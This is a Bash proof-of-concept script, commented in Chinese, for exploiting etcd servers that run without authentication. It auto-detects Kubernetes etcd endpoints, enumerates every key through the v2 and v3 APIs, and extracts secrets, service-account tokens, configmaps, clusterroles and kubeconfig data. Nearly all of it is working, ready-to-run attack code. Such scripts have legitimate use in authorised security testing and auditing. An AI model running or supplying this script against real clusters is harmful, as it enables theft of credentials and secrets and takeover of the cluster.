#!/bin/bash
# =============================================================================
# PoC: etcd 未授权访问数据泄露
# 场景: etcd 未配置认证，可直接通过 API 访问所有数据
# 原理: etcd 默认监听 2379 端口，如未配置 TLS 和认证可读取所有键值
#       包含 Secrets、ConfigMaps、SA tokens 等敏感数据
# 风险等级: 严重 (Critical)
# =============================================================================
# 用法: ./etcd-dump.sh [etcd地址:端口]

set -euo pipefail

ETCD_ENDPOINT="${1:-}"
PROOF_FILE="/tmp/etcd-dump-proof"
CLEANUP_DONE=0

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'

log_info()  { echo -e "${CYAN}[*]${NC} $1"; }
log_ok()    { echo -e "${GREEN}[+]${NC} $1"; }
log_warn()  { echo -e "${YELLOW}[!]${NC} $1"; }
log_error() { echo -e "${RED}[-]${NC} $1"; }

cleanup() {
    if [[ "$CLEANUP_DONE" -eq 1 ]]; then return; fi
    CLEANUP_DONE=1
}
trap cleanup EXIT INT TERM

# ==================== 自动检测 etcd 地址 ====================
detect_etcd() {
    log_info "自动检测 etcd 地址..."

    local endpoints=(
        "127.0.0.1:2379"
        "localhost:2379"
        "etcd:2379"
        "etcd.kube-system:2379"
        "10.96.0.100:2379"  # 常见 K8s etcd service IP
    )

    # 通过环境变量检测
    if [[ -n "${ETCD_ENDPOINTS:-}" ]]; then
        IFS=',' read -ra env_endpoints <<< "$ETCD_ENDPOINTS"
        endpoints=("${env_endpoints[@]}" "${endpoints[@]}")
    fi

    # 从 K8s 配置中检测
    for conf_file in /etc/kubernetes/manifests/etcd.yaml /etc/kubernetes/etcd.conf; do
        if [[ -f "$conf_file" ]]; then
            local detected_ep
            detected_ep=$(grep -oP 'https?://[^"]+:2379' "$conf_file" 2>/dev/null | head -n1 || echo "")
            if [[ -n "$detected_ep" ]]; then
                endpoints=("$detected_ep" "${endpoints[@]}")
                log_info "从配置文件检测到: $detected_ep"
            fi
        fi
    done

    for ep in "${endpoints[@]}"; do
        log_info "尝试连接: $ep"
        local health
        health=$(curl -s --connect-timeout 3 "http://$ep/health" 2>/dev/null || echo "")
        if [[ -n "$health" ]] && echo "$health" | grep -q "true"; then
            log_ok "etcd 可访问: $ep"
            ETCD_ENDPOINT="$ep"
            return 0
        fi

        # 尝试 HTTPS
        health=$(curl -sk --connect-timeout 3 "https://$ep/health" 2>/dev/null || echo "")
        if [[ -n "$health" ]] && echo "$health" | grep -q "true"; then
            log_ok "etcd 可访问 (HTTPS): $ep"
            ETCD_ENDPOINT="$ep"
            # 需要证书
            log_warn "使用 HTTPS，可能需要客户端证书"
            return 0
        fi
    done

    log_error "未找到可访问的 etcd"
    return 1
}

# ==================== etcd API 请求 ====================
etcd_api() {
    local endpoint="$1"
    local path="$2"

    # 判断是 v2 还是 v3 API
    if [[ "$path" == "/v2/"* ]] || [[ "$path" == "/v3/"* ]]; then
        curl -s --connect-timeout 5 "http://${ETCD_ENDPOINT}${path}" 2>/dev/null
    else
        # v3 API 使用 gRPC-gateway
        curl -s --connect-timeout 5 \
            -X POST \
            -H "Content-Type: application/json" \
            -d "$path" \
            "http://${ETCD_ENDPOINT}/v3/kv/range" 2>/dev/null
    fi
}

# ==================== 获取 etcd 版本和信息 ====================
get_etcd_info() {
    log_info "获取 etcd 版本信息..."

    local version
    version=$(curl -s "http://${ETCD_ENDPOINT}/version" 2>/dev/null || echo "{}")
    echo ""
    echo "=== etcd 版本信息 ==="
    echo "$version" | python3 -c "import sys,json; d=json.load(sys.stdin); print(f'  版本: {d.get(\"etcdserver\",\"unknown\")}\n  集群: {d.get(\"etcdcluster\",\"unknown\")}')" 2>/dev/null || echo "$version"
    echo "====================="
    echo ""
}

# ==================== 列出所有键 (v2 API) ====================
dump_keys_v2() {
    log_info "通过 v2 API 枚举键..."

    local keys_response
    keys_response=$(curl -s "http://${ETCD_ENDPOINT}/v2/keys/?recursive=true" 2>/dev/null || echo "")

    if [[ -z "$keys_response" ]]; then
        log_warn "v2 API 无响应"
        return 1
    fi

    if echo "$keys_response" | grep -q "Key not found\|404"; then
        log_warn "v2 API 不可用或键为空"
        return 1
    fi

    echo ""
    echo "=== etcd v2 键列表 ==="
    echo "$keys_response" | python3 -c "
import sys, json

def print_keys(node, prefix=''):
    key = node.get('key', '')
    value = node.get('value', None)
    if value:
        # 截断过长的值
        display_val = value[:200] + '...' if len(value) > 200 else value
        print(f'{prefix}{key}: {display_val}')
    for child in node.get('nodes', []):
        print_keys(child, prefix)

try:
    data = json.load(sys.stdin)
    node = data.get('node', data)
    print_keys(node)
except Exception as e:
    print(f'  解析失败: {e}')
" 2>/dev/null
    echo "======================"
    echo ""

    return 0
}

# ==================== 列出所有键 (v3 API) ====================
dump_keys_v3() {
    log_info "通过 v3 API 枚举键..."

    # v3 API 使用 base64 编码的键
    local range_request='{"key": "Lw==", "range_end": "AA==", "keys_only": true}'
    # Lw== 是 "/" 的 base64, AA== 是用于范围查询的结束键

    local keys_response
    keys_response=$(curl -s -X POST \
        -H "Content-Type: application/json" \
        -d "$range_request" \
        "http://${ETCD_ENDPOINT}/v3/kv/range" 2>/dev/null || echo "")

    if [[ -z "$keys_response" ]]; then
        log_warn "v3 API 无响应"
        return 1
    fi

    echo ""
    echo "=== etcd v3 键列表 (前50个) ==="
    echo "$keys_response" | python3 -c "
import sys, json, base64

try:
    data = json.load(sys.stdin)
    kvs = data.get('kvs', [])
    count = 0
    for kv in kvs:
        key = base64.b64decode(kv.get('key', '')).decode('utf-8', errors='replace')
        count += 1
        if count <= 50:
            print(f'  {key}')
    print(f'  ... 共 {len(kvs)} 个键')
except Exception as e:
    print(f'  解析失败: {e}')
" 2>/dev/null
    echo "==============================="
    echo ""

    return 0
}

# ==================== 提取敏感数据 ====================
extract_secrets() {
    log_info "提取敏感数据..."

    # v2 API 敏感键路径
    local sensitive_keys_v2=(
        "/v2/keys/registry/secrets"
        "/v2/keys/registry/secrets/kube-system"
        "/v2/keys/registry/secrets/default"
    )

    for key in "${sensitive_keys_v2[@]}"; do
        local response
        response=$(curl -s "http://${ETCD_ENDPOINT}${key}?recursive=true" 2>/dev/null || echo "")
        if [[ -n "$response" ]] && [[ "$response" != *"Key not found"* ]]; then
            log_ok "发现敏感数据: $key"
            echo "$response" | python3 -c "
import sys, json
data = json.load(sys.stdin)
node = data.get('node', {})
for n in node.get('nodes', []):
    key = n.get('key', '')
    val = n.get('value', '')
    if val:
        print(f'  {key}: {val[:200]}')
" 2>/dev/null || true
        fi
    done

    # v3 API 搜索敏感数据
    local sensitive_prefixes=(
        "/registry/secrets"
        "/registry/serviceaccounts"
        "/registry/configmaps"
        "/registry/clusterroles"
    )

    for prefix in "${sensitive_prefixes[@]}"; do
        local encoded_prefix
        encoded_prefix=$(echo -n "$prefix" | base64 2>/dev/null || echo "")
        [[ -z "$encoded_prefix" ]] && continue

        # 构建范围查询 (prefix scan)
        local end_char
        end_char=$(echo -n "${prefix}0" | base64 2>/dev/null || echo "")

        local request="{\"key\": \"$encoded_prefix\", \"range_end\": \"$end_char\"}"
        local response
        response=$(curl -s -X POST \
            -H "Content-Type: application/json" \
            -d "$request" \
            "http://${ETCD_ENDPOINT}/v3/kv/range" 2>/dev/null || echo "")

        if [[ -n "$response" ]] && [[ "$response" != "null" ]]; then
            local count
            count=$(echo "$response" | python3 -c "import sys,json; print(len(json.load(sys.stdin).get('kvs',[])))" 2>/dev/null || echo "0")
            if [[ "$count" -gt 0 ]]; then
                log_ok "前缀 '$prefix' 有 $count 个条目"
            fi
        fi
    done
}

# ==================== 提取 kubeconfig ====================
extract_kubeconfig() {
    log_info "尝试提取 kubeconfig..."

    # etcd 中可能存储的 kubeconfig 相关键
    local kubeconfig_keys=(
        "/v2/keys/registry/configmaps/kube-system/extension-apiserver-authentication"
    )

    for key in "${kubeconfig_keys[@]}"; do
        local response
        response=$(curl -s "http://${ETCD_ENDPOINT}${key}" 2>/dev/null || echo "")
        if [[ -n "$response" ]] && echo "$response" | grep -q "kubeconfig\|client-key\|client-certificate"; then
            log_ok "发现 kubeconfig 相关数据"
            echo "$response" | python3 -m json.tool 2>/dev/null | head -n 30 || echo "$response" | head -c 500
        fi
    done
}

# ==================== 主逻辑 ====================
main() {
    echo "============================================="
    echo " etcd 未授权访问数据泄露 PoC"
    echo "============================================="
    echo ""

    # 步骤1: 检测 etcd
    if [[ -z "$ETCD_ENDPOINT" ]]; then
        detect_etcd || exit 1
    else
        log_info "使用指定地址: $ETCD_ENDPOINT"
    fi

    # 步骤2: 获取信息
    get_etcd_info

    # 步骤3: 枚举键
    dump_keys_v2 || dump_keys_v3 || {
        log_error "无法枚举 etcd 键"
        exit 1
    }

    # 步骤4: 提取敏感数据
    extract_secrets

    # 步骤5: 提取 kubeconfig
    extract_kubeconfig

    echo ""
    log_ok "etcd 数据转储完成"
    echo "etcd 未授权访问数据泄露成功" > "$PROOF_FILE"
}

main "$@"
